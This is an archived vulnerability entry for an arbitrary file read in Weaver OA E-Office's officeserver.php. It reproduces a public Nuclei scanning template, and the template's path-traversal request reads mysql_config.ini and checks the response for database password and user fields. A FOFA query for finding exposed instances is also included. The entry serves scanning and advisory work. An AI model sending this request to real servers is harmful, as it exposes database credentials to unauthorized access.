---
title: 'weaver-officeserver-lfi: OA E-Office officeserver.php Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: weaver-officeserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-officeserver-lfi.yaml
biupoc_url: https://poc.biu.life/ti/bTOV_W63-FNWUkOaD1Fok5Hlvx6Y7_oKJ3r5DE29Fi-uf95poeb0jV0evJ0I5ABc54i4SMMFRX_cr5PgXOOHksUl6NP60qY2P84ucUAl5ujE
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer-fileread.html
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://nvd.nist.gov/vuln/detail/CVE-2022-50993
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-OfficeServer.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20OfficeServer.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer2-fileread.html
---

# weaver-officeserver-lfi: OA E-Office officeserver.php Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bTOV_W63-FNWUkOaD1Fok5Hlvx6Y7_oKJ3r5DE29Fi-uf95poeb0jV0evJ0I5ABc54i4SMMFRX_cr5PgXOOHksUl6NP60qY2P84ucUAl5ujE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver-officeserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the OA E-Office officeserver.php file. An attacker can download any file on the server through the vulnerability.

## PoC

```yaml
id: weaver-officeserver-lfi

info:
  name: OA E-Office officeserver.php Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the OA E-Office officeserver.php file. An attacker can download any file on the server through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-office
    fofa-query: app="泛微-EOffice"
  tags: weaver,e-cology,oa,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/iweboffice/officeserver.php?OPTION=LOADFILE&FILENAME=../mysql_config.ini"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "datapassword ="
          - "datauser ="
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220233dac2c5301fcd96fc115c6862cdcf4928772113e836bb0714b6ca9a3b27467022024252017c267c054a266900b484ca4c8cb9683639026f44d791f22531265069a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-officeserver-lfi-oa-e-office-officeserver-php-arbitrary-file-read.yaml`](../../pocs/2025/2025_weaver-officeserver-lfi-oa-e-office-officeserver-php-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-officeserver-lfi.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer-fileread.html
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://nvd.nist.gov/vuln/detail/CVE-2022-50993
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-OfficeServer.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20OfficeServer.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer2-fileread.html
